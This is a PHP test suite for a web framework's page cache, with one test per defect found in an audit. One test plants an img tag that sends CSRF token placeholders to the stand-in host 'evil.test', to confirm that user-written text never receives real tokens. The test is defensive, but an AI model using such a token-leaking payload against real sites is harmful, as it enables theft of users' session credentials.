<?php

namespace Luany\Framework\Tests\Cache;

use Luany\Core\Http\Request;
use Luany\Core\Http\Response;
use Luany\Core\Middleware\MiddlewareInterface;
use Luany\Core\Routing\Route;
use Luany\Framework\Application;
use Luany\Framework\Contracts\SessionInterface;
use Luany\Framework\Security\CsrfToken;

/** One test per page cache defect found by the audit of 2026-12-28. */
class PageCacheAuditTest extends PageCacheTestCase
{
    protected function bindings(Application $app): void
    {
        ArraySession::$store = [];
        ArraySession::$issued = null;
        $app->singleton('session', fn () => new ArraySession());
        $app->singleton(SessionInterface::class, fn (Application $app) => $app->make('session'));
    }

    public function test_a_head_request_never_empties_the_page(): void
    {
        $this->get('/products/1', method: 'HEAD');
        $this->assertSame('Atlas|10|Books', $this->get('/products/1')->getBody());

        $renders = self::$renders;
        $this->assertSame('', $this->get('/products/1', method: 'HEAD')->getBody());
        $this->assertSame($renders, self::$renders, 'HEAD is served from the GET page');
    }

    public function test_text_written_by_users_never_receives_a_token(): void
    {
        $evil = '';
        Route::get('/comment', function () use (&$evil) {
            return Response::make($evil . '<input value="' . csrf_token() . '">');
        })->cache(ttl: 600);
        ArraySession::$store['victim'] = ['user_id' => 7, CsrfToken::SESSION_KEY => str_repeat('a', 64)];

        // The old constant, and the shape of the new placeholder.
        $evil = '<img src="//evil.test?t=__luany_csrf_token__&u=__luany_csrf_' . str_repeat('0', 32) . '__">';
        foreach ([[], [], ['PHPSESSID' => 'victim']] as $cookies) {
            $body = $this->get('/comment', cookies: $cookies)->getBody();
            $this->assertStringStartsWith($evil, $body);
            $this->assertMatchesRegularExpression('/value="[0-9a-f]{64}"/', $body);
        }
    }

    public function test_every_middleware_runs_on_a_cached_page(): void
    {
        Route::get('/secret', function () { self::$renders++; return Response::make('CONFIDENTIAL'); })
            ->cache(ttl: 600)
            ->middleware(new class implements MiddlewareInterface {
                public function handle(Request $request, callable $next): Response
                {
                    return $request->header('X-Api-Key') === 'k'
                        ? $next($request)->header('X-Origin', (string) $request->header('Origin'))
                        : Response::forbidden();
                }
            });
        $get = fn (array $headers) => $this->get('/secret', $headers);

        $this->assertSame(403, $get([])->getStatusCode());
        $this->assertSame('a', $get(['X-Api-Key' => 'k', 'Origin' => 'a'])->getHeaders()['X-Origin']);
        $this->assertSame(403, $get([])->getStatusCode());
        $second = $get(['X-Api-Key' => 'k', 'Origin' => 'b']);
        $this->assertSame(['CONFIDENTIAL', 'b'], [$second->getBody(), $second->getHeaders()['X-Origin']]);
        $this->assertSame(1, self::$renders, 'the second one came from the cache');
    }

    public function test_what_middleware_reads_from_the_database_invalidates_the_page(): void
    {
        $menu = '';
        Route::get('/with-menu', function () use (&$menu) { self::$renders++; return Response::make($menu); })
            ->cache(ttl: 600)
            ->middleware(new class ($menu) implements MiddlewareInterface {
                public function __construct(private string &$menu) {}
                public function handle(Request $request, callable $next): Response
                {
                    $this->menu = (string) CacheCategory::find(1)?->name;

                    return $next($request);
                }
            });
        $this->get('/with-menu');
        $this->assertTrue($this->served('/with-menu'));

        CacheCategory::find(1)?->update(['name' => 'Novels']);
        $this->assertSame('Novels', $this->get('/with-menu')->getBody());
    }

    public function test_a_page_that_reads_a_cookie_or_header_is_shared_only_when_vary_names_it(): void
    {
        $page = function (Request $request) {
            self::$renders++;
            return Response::make($request->cookie('currency', 'AOA') . $request->header('X-Country', 'ao'));
        };
        Route::get('/price', $page)->cache(ttl: 600);
        Route::get('/price-vary', $page)->cache(ttl: 600, vary: ['cookie:currency', 'header:X_Country']);

        $this->assertSame('EURpt', $this->get('/price', ['X-Country' => 'pt'], ['currency' => 'EUR'])->getBody());
        $this->assertSame('AOAao', $this->get('/price')->getBody());
        $this->assertFalse($this->served('/price'));

        self::$renders = 0;
        foreach ([1, 2] as $_) {
            $this->assertSame('EURao', $this->get('/price-vary', cookies: ['currency' => 'EUR'])->getBody());
            $this->assertSame('AOApt', $this->get('/price-vary', ['X-Country' => 'pt'])->getBody());
            $this->assertSame('AOAao', $this->get('/price-vary')->getBody());
        }
        $this->assertSame(3, self::$renders, 'one page for each value');
    }

    public function test_a_page_that_flashes_a_message_is_not_shared(): void
    {
        Route::get('/welcome', function () { self::$renders++; flash('info', 'first'); return Response::make('hi'); })->cache(ttl: 600);
        $this->get('/welcome');
        $this->assertFalse($this->served('/welcome'));
    }

    public function test_a_store_that_cannot_be_written_breaks_nothing(): void
    {
        file_put_contents($this->base . '/blocked', ''); // a file where the directory should be: fails for root too
        $_ENV['PAGE_CACHE_PATH'] = $_SERVER['PAGE_CACHE_PATH'] = $this->base . '/blocked/pages';
        try {
            $this->boot();
            $this->assertSame('Atlas|10|Books', $this->get('/products/1')->getBody());
            $this->assertTrue((bool) CacheProduct::find(1)?->update(['price' => 99]));
            $this->assertSame('Atlas|99|Books', $this->get('/products/1')->getBody());
            $log = implode('', array_map('file_get_contents', glob($this->base . '/storage/logs/*') ?: []));
            $this->assertSame(1, substr_count($log, 'Unhandled RuntimeException'), 'reported once');
        } finally {
            unset($_ENV['PAGE_CACHE_PATH'], $_SERVER['PAGE_CACHE_PATH']);
        }
    }

    public function test_new_directories_have_the_permissions_of_the_one_above(): void
    {
        chmod($this->base . '/storage/cache', 0775);
        $umask = umask(0022);
        try {
            page_cache()?->flush();
            page_cache()?->forget('x');
        } finally {
            umask($umask);
        }
        foreach (['pages', 'pages/tags'] as $dir) {
            $this->assertSame(0775, fileperms($this->base . '/storage/cache/' . $dir) & 0777, $dir);
        }
    }

    public function test_pages_stored_by_an_earlier_version_are_ignored(): void
    {
        $this->get('/products/1');
        foreach (glob($this->base . '/storage/cache/pages/pages/*/*') ?: [] as $file) {
            $page = unserialize((string) file_get_contents($file));
            unset($page['csrf']);
            $page['body'] = 'old';
            file_put_contents($file, serialize($page));
        }
        $this->boot();
        $this->assertSame('Atlas|10|Books', $this->get('/products/1')->getBody());
    }
}
